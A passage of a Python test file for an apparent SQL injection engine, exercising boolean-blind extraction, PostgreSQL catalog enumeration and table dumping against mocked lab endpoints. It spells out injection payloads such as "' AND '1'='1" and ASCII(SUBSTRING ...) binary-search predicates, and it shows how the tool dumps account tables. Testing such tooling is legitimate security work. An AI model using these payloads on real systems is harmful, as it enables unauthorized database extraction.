    rows = sql_engine.dump_postgresql_table_data(
        endpoint, "id", lambda _url: baseline,
        schema_name="public", table_name="lab_accounts",
        columns=("id", "username", "display_name", "avatar"),
        boolean_true_suffix=" AND 1=1",
        boolean_false_suffix=" AND 1=2",
        baseline=baseline,
    )
    assert rows == (("1", "alice", "[NULL]", "0x00FF"),)
    assert any("ORDER BY ctid LIMIT 1 OFFSET 0" in expression for expression in seen)


def test_postgresql_dump_predicates_fit_current_lab_limit_with_compact_range():
    import re
    from urllib.parse import parse_qs, urlsplit
    from swarm.engines.sql import engine as sql_engine
    from swarm.engines.sql.adapters.postgresql import dump_cell_expression

    url = "http://127.0.0.1:8080/?id=1"
    true_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"
    baseline = response(url, true_body)
    expression = dump_cell_expression("public", "lab_accounts", "display_name", 2)
    token = "V"
    payloads = []

    def request(candidate):
        value = parse_qs(urlsplit(candidate).query)["id"][0]
        payloads.append(value)
        assert len(value.encode("utf-8")) <= 512
        if "LENGTH(COALESCE" in value:
            threshold = int(re.search(r"\)\)>(\d+)\)-- $", value).group(1))
            matched = len(token) > threshold
        elif "NOT BETWEEN 32 AND 126" in value:
            matched = False
        elif "<32 OR" in value:
            matched = False
        elif "ASCII(SUBSTRING" in value:
            match = re.search(r",(\d+),1\)\)>(\d+)\)-- $", value)
            assert match is not None
            position, threshold = map(int, match.groups())
            code = ord(token[position - 1]) if position <= len(token) else 0
            matched = code > threshold
        else:
            matched = value.endswith("'1'='1")
        return response(candidate, true_body if matched else false_body)

    context = classify_parameter_context("id", "1")
    _predicate, scalar = sql_engine._generic_boolean_scalar_extractor(
        url, "id", "1", context, request, lambda *_args, **_kwargs: None, baseline,
        "' AND '1'='1", "' AND '1'='2",
    )
    assert scalar(expression, 1024, "LENGTH", "SUBSTRING") == "V"
    # Four controls establish the oracle, followed by eleven length-search,
    # seven character-search, and one range-validation request. Each search
    # predicate is now sent once; the enclosing catalog operation still
    # performs repeated exact-value verification before accepting the scalar.
    assert len(payloads) == 23
    assert any("NOT BETWEEN 32 AND 126" in value for value in payloads)
    assert not any("<32 OR" in value for value in payloads)


def test_postgresql_boolean_dump_preserves_empty_unicode_and_binary_and_repeats(monkeypatch):
    from swarm.engines.sql import engine as sql_engine

    endpoint = "https://example.test/item?id=1"
    baseline = response(endpoint, b"<html>record</html>")
    tokens = {
        '"id"': "V2d3432",
        '"text_value"': "V" + "Cebu · 日本語".encode("utf-8").hex(),
        '"empty_text"': "V",
        '"nullable"': "N",
        '"raw"': "B00ff",
    }
    calls = {}

    def fake_extractor(*args, **kwargs):
        def predicate(_expression):
            return True

        def scalar(expression, max_length, length_function, substring_function):
            if "SELECT 'R'" in expression:
                return "R" if "OFFSET 0" in expression else ""
            for fragment, token in tokens.items():
                if fragment in expression:
                    calls[fragment] = calls.get(fragment, 0) + 1
                    return token
            raise AssertionError(expression)
        return predicate, scalar

    monkeypatch.setattr(sql_engine, "_generic_boolean_scalar_extractor", fake_extractor)
    rows = sql_engine.dump_postgresql_table_data(
        endpoint, "id", lambda _url: baseline,
        schema_name="public", table_name="edge_values",
        columns=("id", "text_value", "empty_text", "nullable", "raw"),
        boolean_true_suffix=" AND 1=1",
        boolean_false_suffix=" AND 1=2",
        baseline=baseline,
    )
    assert rows == (("-42", "Cebu · 日本語", "", "[NULL]", "0x00FF"),)
    assert set(calls) == set(tokens)
    assert all(count == 2 for count in calls.values())


@pytest.mark.parametrize(
    ("first", "second", "message"),
    [
        ("V31", "V32", "not repeatable"),
        ("Vzz", "Vzz", "malformed cell metadata"),
        ("Vff", "Vff", "not valid UTF-8"),
    ],
)
def test_postgresql_boolean_dump_rejects_untrusted_cell_results(
    monkeypatch, first, second, message
):
    from swarm.engines.sql import engine as sql_engine

    endpoint = "https://example.test/item?id=1"
    baseline = response(endpoint, b"<html>record</html>")
    cell_values = iter((first, second))

    def fake_extractor(*args, **kwargs):
        def predicate(_expression):
            return True

        def scalar(expression, max_length, length_function, substring_function):
            if "SELECT 'R'" in expression:
                return "R" if "OFFSET 0" in expression else ""
            return next(cell_values)
        return predicate, scalar

    monkeypatch.setattr(sql_engine, "_generic_boolean_scalar_extractor", fake_extractor)
    with pytest.raises(ValueError, match=message):
        sql_engine.dump_postgresql_table_data(
            endpoint, "id", lambda _url: baseline,
            schema_name="public", table_name="edge_values",
            columns=("id",), boolean_true_suffix=" AND 1=1",
            boolean_false_suffix=" AND 1=2", baseline=baseline,
        )


def test_postgresql_boolean_dump_rejects_more_than_eight_columns():
    from swarm.engines.sql.engine import dump_postgresql_table_data

    endpoint = "https://example.test/item?id=1"
    baseline = response(endpoint, b"<html>record</html>")
    with pytest.raises(ValueError, match="one to eight"):
        dump_postgresql_table_data(
            endpoint, "id", lambda _url: baseline,
            schema_name="public", table_name="lab_accounts",
            columns=tuple(f"column_{index}" for index in range(9)),
            boolean_true_suffix=" AND 1=1",
            boolean_false_suffix=" AND 1=2",
            baseline=baseline,
        )


def test_mysql_dump_rejects_field_over_65536_byte_safety_limit():
    from swarm.engines.sql.engine import _decode_mysql_dump_fields

    raw = b"x" * 65537
    with pytest.raises(ValueError, match="65536-byte safety limit"):
        _decode_mysql_dump_fields("V" + raw.hex(), 1)


def test_generic_boolean_oracle_revalidation_aborts_before_scalar_extraction():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import (
        _generic_boolean_scalar_extractor, classify_parameter_context,
    )

    url = "https://example.test/item?id=7"
    baseline_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"
    baseline = response(url, baseline_body)
    calls = []
    reports = []
    false_control_calls = 0

    def request(candidate):
        nonlocal false_control_calls
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        calls.append(payload)
        if payload.endswith(" AND 1=1"):
            return response(candidate, baseline_body)
        if payload.endswith(" AND 1=2"):
            false_control_calls += 1
            # First FALSE control differs from TRUE, but the repeated FALSE
            # control changes back to TRUE. This oracle is not stable.
            return response(
                candidate,
                false_body if false_control_calls == 1 else baseline_body,
            )
        pytest.fail("Scalar extraction must not start after failed revalidation.")

    with pytest.raises(ValueError, match="Stored Boolean oracle revalidation failed"):
        _generic_boolean_scalar_extractor(
            url, "id", "7", classify_parameter_context("id", "7"),
            request, lambda *args, **kwargs: reports.append((args, kwargs)),
            baseline, " AND 1=1", " AND 1=2",
        )

    assert len(calls) == 4
    assert len(reports) == 4
    assert [item[1]["phase"] for item in reports] == ["oracle_revalidation"] * 4
    assert [item[0][3] for item in reports] == [
        "TRUE_CLASS", "TRUE_CLASS", "UNKNOWN_CLASS", "TRUE_CLASS",
    ]


def test_boolean_scalar_hex_alphabet_reduces_character_predicates():
    from urllib.parse import parse_qs, urlsplit
    from swarm.engines.sql.engine import _generic_boolean_scalar_extractor

    url = "http://127.0.0.1/item.php?id=1"
    value = "0,0"
    baseline = response(url, b"TRUE")
    requests = []

    def request(candidate):
        requests.append(candidate)
        submitted = parse_qs(urlsplit(candidate).query)["id"][0]
        if submitted.endswith("' AND '1'='1"):
            return response(candidate, b"TRUE")
        if submitted.endswith("' AND '1'='2"):
            return response(candidate, b"FALSE")
        match = __import__("re").search(r" AND \((.*)\)-- $", submitted)
        assert match, submitted
        predicate = match.group(1)
        length_match = __import__("re").fullmatch(
            r"LENGTH\(COALESCE\(\('0,0'\),''\)\)>(\d+)", predicate
        )
        char_match = __import__("re").fullmatch(
            r"ASCII\(SUBSTRING\(\('0,0'\),(\d+),1\)\)>(\d+)", predicate
        )
        if length_match:
            result = len(value) > int(length_match.group(1))
        elif char_match:
            position, threshold = map(int, char_match.groups())
            result = ord(value[position - 1]) > threshold
        else:
            raise AssertionError(f"Unexpected scalar predicate: {predicate}")
        return response(candidate, b"TRUE" if result else b"FALSE")

    def report(*args, **kwargs):
        pass

    _predicate, scalar = _generic_boolean_scalar_extractor(
        url, "id", "1", classify_parameter_context("id", "1"),
        request, report, baseline,
        "' AND '1'='1", "' AND '1'='2",
    )
    recovered = scalar(
        "'0,0'", 10, "LENGTH", "SUBSTRING",
        character_alphabet="0123456789abcdef,",
    )

    assert recovered == value
    # Four controls, four length-search requests, and five binary-search
    # predicates per character. Full-scalar equality is checked by the caller.
    assert len(requests) == 4 + 4 + (len(value) * 5)


@pytest.mark.parametrize("alphabet", [
    123,
    "",
    "a",
    "aa",
    "ab\n",
    "abé",
    "ab\x00",
    "".join(chr(code) for code in range(32, 97)),
])
def test_boolean_scalar_rejects_invalid_character_alphabets(alphabet):
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import _generic_boolean_scalar_extractor

    url = "http://127.0.0.1/item.php?id=1"
    baseline_body = b"TRUE"
    false_body = b"FALSE"
    calls = []

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        calls.append(payload)
        if payload.endswith("' AND '1'='1"):
            return response(candidate, baseline_body)
        if payload.endswith("' AND '1'='2"):
            return response(candidate, false_body)
        pytest.fail("Invalid alphabet must be rejected before scalar predicates.")

    _predicate, scalar = _generic_boolean_scalar_extractor(
        url, "id", "1", classify_parameter_context("id", "1"),
        request, lambda *args, **kwargs: None, response(url, baseline_body),
        "' AND '1'='1", "' AND '1'='2",
    )
    with pytest.raises(ValueError, match="character alphabet is invalid"):
        scalar("'x'", 10, "LENGTH", "SUBSTRING", character_alphabet=alphabet)
    assert len(calls) == 4


def _postgresql_catalog_request(raw_value, *, corrupt_character_search=False):
    """Build a realistic Boolean oracle request handler for a catalog scalar."""
    import re
    from urllib.parse import parse_qs, unquote_plus, urlsplit

    # The catalog expressions wrap native SQL results in COALESCE(..., '').
    value = "" if raw_value is None else raw_value
    true_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"
    calls = []

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        calls.append(payload)
        if payload.endswith("' AND '1'='1"):
            return response(candidate, true_body)
        if payload.endswith("' AND '1'='2"):
            return response(candidate, false_body)
        match = re.search(r"' AND \((.*)\)-- $", payload)
        assert match, payload
        predicate = match.group(1)
        if predicate == "current_database() = E'swarm_lab'":
            result = True
        else:
            length_match = re.fullmatch(
                r"LENGTH\(.*\)>(\d+)", predicate
            )
            char_match = re.fullmatch(
                r"ASCII\(SUBSTRING\(\(.*\),(\d+),1\)\)>(\d+)", predicate
            )
            equality_match = re.fullmatch(
                r"COALESCE\(\(.*\),''\) = '(.*)'", predicate
            )
            if length_match:
                result = len(value) > int(length_match.group(1))
            elif char_match:
                position, threshold = map(int, char_match.groups())
                if corrupt_character_search:
                    result = False
                else:
                    code = ord(value[position - 1]) if position <= len(value) else 0
                    result = code > threshold
            elif equality_match:
                result = value == equality_match.group(1)
            else:
                raise AssertionError(f"Unexpected catalog predicate: {predicate}")
        return response(candidate, true_body if result else false_body)

    return request, calls, true_body


@pytest.mark.parametrize(
    ("operation", "kwargs", "raw_value", "expected_column"),
    [
        ("databases", {}, "41614162", None),
        ("schemas", {"database_name": "swarm_lab"}, "467075626c6963", None),
        ("tables", {"database_name": "swarm_lab", "schema_name": "public"}, "4161", None),
        (
            "columns",
            {"database_name": "swarm_lab", "schema_name": "public", "table_name": "articles"},
            "6964:bigint", (("id", "bigint"),),
        ),
    ],
)
def test_postgresql_catalog_real_extractor_uses_restricted_or_verified_requests(
    operation, kwargs, raw_value, expected_column,
):
    from swarm.engines.sql.engine import enumerate_postgresql_metadata

    url = "http://127.0.0.1/item.php?id=1"
    request, calls, true_body = _postgresql_catalog_request(raw_value)
    result = enumerate_postgresql_metadata(
        url, "id", request, operation=operation,
        baseline=response(url, true_body),
        boolean_true_suffix="' AND '1'='1",
        boolean_false_suffix="' AND '1'='2",
        **kwargs,
    )
    if operation == "columns":
        assert result.columns == expected_column
    else:
        field = {"databases": "schemas", "schemas": "schemas", "tables": "tables"}[operation]
        expected = {
            "41614162": ("a", "b"),
            "467075626c6963": ("public",),
            "4161": ("a",),
        }[raw_value]
        assert getattr(result, field) == expected
    # Every scalar predicate is sent once; exact full-scalar equality is sent
    # twice for repeatable verification.
    assert sum("COALESCE((" in call and ") = '" in call for call in calls) == 2
    if operation in {"databases", "schemas", "tables"}:
        assert not any("<32 OR" in call or "NOT BETWEEN" in call for call in calls)
        assert all(
            not ("ASCII(SUBSTRING" in call and ">79" in call) for call in calls
        )
    else:
        # Column metadata keeps general printable-ASCII extraction but skips
        # the redundant per-character range probe because the exact recovered
        # value is verified below.
        assert not any("<32 OR" in call or "NOT BETWEEN" in call for call in calls)


def test_postgresql_catalog_exact_request_counts_for_hex_alphabet():
    from swarm.engines.sql.engine import enumerate_postgresql_metadata

    url = "http://127.0.0.1/item.php?id=1"
    raw_value = "41614162"
    request, calls, true_body = _postgresql_catalog_request(raw_value)
    result = enumerate_postgresql_metadata(
        url, "id", request, operation="databases",
        baseline=response(url, true_body),
        boolean_true_suffix="' AND '1'='1",
        boolean_false_suffix="' AND '1'='2",
    )
    assert result.schemas == ("a", "b")
    # Four oracle controls + eight length-search predicates + 40 four-bit
    # alphabet character predicates + two exact-value verification requests.
    assert len(calls) == 46


def test_postgresql_catalog_rejects_incorrect_extraction_by_exact_scalar_verification():
    from swarm.engines.sql.engine import enumerate_postgresql_metadata

    url = "http://127.0.0.1/item.php?id=1"
    raw_value = "4161"
    request, calls, true_body = _postgresql_catalog_request(
        raw_value, corrupt_character_search=True,
    )
    with pytest.raises(ValueError, match="failed repeatable value verification"):
        enumerate_postgresql_metadata(
            url, "id", request, operation="databases",
            baseline=response(url, true_body),
            boolean_true_suffix="' AND '1'='1",
            boolean_false_suffix="' AND '1'='2",
        )
    # Corrupted character searches reconstruct a different hex stream; exact
    # full-value verification rejects it before catalog decoding.
    assert len(calls) == 30
    assert sum("COALESCE((" in call and "= '00000'" in call for call in calls) == 2


@pytest.mark.parametrize(
    ("operation", "kwargs", "expected_calls"),
    [
        ("databases", {}, 14),
        ("schemas", {"database_name": "swarm_lab"}, 16),
        ("tables", {"database_name": "swarm_lab", "schema_name": "public"}, 16),
        (
            "columns",
            {"database_name": "swarm_lab", "schema_name": "public", "table_name": "articles"},
            16,
        ),
    ],
)
def test_postgresql_catalog_empty_result_verifies_empty_scalar_and_decodes_empty(
    operation, kwargs, expected_calls,
):
    from swarm.engines.sql.engine import enumerate_postgresql_metadata

    url = "http://127.0.0.1/item.php?id=1"
    request, calls, true_body = _postgresql_catalog_request("")
    result = enumerate_postgresql_metadata(
        url, "id", request, operation=operation,
        baseline=response(url, true_body),
        boolean_true_suffix="' AND '1'='1",
        boolean_false_suffix="' AND '1'='2",
        **kwargs,
    )
    assert result.schemas == ()
    assert result.tables == ()
    assert result.columns == ()
    assert len(calls) == expected_calls


def test_boolean_scalar_full_value_verification_skips_redundant_printable_guard():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import _generic_boolean_scalar_extractor

    url = "http://127.0.0.1/item.php?id=1"
    value = "a:1"
    true_body = b"TRUE"
    false_body = b"FALSE"
    calls = []

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        calls.append(payload)
        if payload.endswith("' AND '1'='1"):
            return response(candidate, true_body)
        if payload.endswith("' AND '1'='2"):
            return response(candidate, false_body)
        match = __import__("re").search(r" AND \((.*)\)-- $", payload)
        assert match, payload
        predicate = match.group(1)
        length_match = __import__("re").fullmatch(
            r"LENGTH\(COALESCE\(\('a:1'\),''\)\)>(\d+)", predicate
        )
        char_match = __import__("re").fullmatch(
            r"ASCII\(SUBSTRING\(\('a:1'\),(\d+),1\)\)>(\d+)", predicate
        )
        if length_match:
            matched = len(value) > int(length_match.group(1))
        elif char_match:
            position, threshold = map(int, char_match.groups())
            matched = ord(value[position - 1]) > threshold
        else:
            raise AssertionError(f"Unexpected scalar predicate: {predicate}")
        return response(candidate, true_body if matched else false_body)

    _predicate, scalar = _generic_boolean_scalar_extractor(
        url, "id", "1", classify_parameter_context("id", "1"),
        request, lambda *args, **kwargs: None, response(url, true_body),
        "' AND '1'='1", "' AND '1'='2",
    )
    assert scalar(
        "'a:1'", 10, "LENGTH", "SUBSTRING", verify_printable_range=False,
    ) == value
    assert len(calls) == 4 + 4 + 18
    assert not any("<32 OR" in call or "NOT BETWEEN" in call for call in calls)

def test_postgresql_catalog_null_column_result_verifies_empty_and_decodes_empty():
    from swarm.engines.sql.engine import enumerate_postgresql_metadata

    url = "http://127.0.0.1/item.php?id=1"
    request, calls, true_body = _postgresql_catalog_request(None)
    result = enumerate_postgresql_metadata(
        url, "id", request, operation="columns",
        database_name="swarm_lab", schema_name="public", table_name="articles",
        baseline=response(url, true_body),
        boolean_true_suffix="' AND '1'='1",
        boolean_false_suffix="' AND '1'='2",
    )
    assert result.columns == ()
    assert sum("COALESCE((" in call and "= ''" in call for call in calls) == 2
    assert len(calls) == 16



def test_postgresql_length_prefixed_catalog_decoder_preserves_names_and_rejects_truncation():
    from swarm.engines.sql.adapters.postgresql import decode_length_prefixed_hex_list

    # Character-length-prefixed UTF-8 names: "foo" followed by "public".
    assert decode_length_prefixed_hex_list("43666f6f467075626c6963", 10) == ("foo", "public")
    assert decode_length_prefixed_hex_list("43e697a5e69cace8aa9e", 10) == ("日本語",)
    oversized_identifier = "56" + ("e697a5" * 22)
    with pytest.raises(ValueError, match="identifier byte limit"):
        decode_length_prefixed_hex_list(oversized_identifier, 10)
    assert decode_length_prefixed_hex_list("", 10) == ()
    for malformed in ("0", "00", "016", "2000", "zz"):
        with pytest.raises(ValueError):
            decode_length_prefixed_hex_list(malformed, 10)
    with pytest.raises(ValueError, match="item limit"):
        decode_length_prefixed_hex_list("41614162", 1)
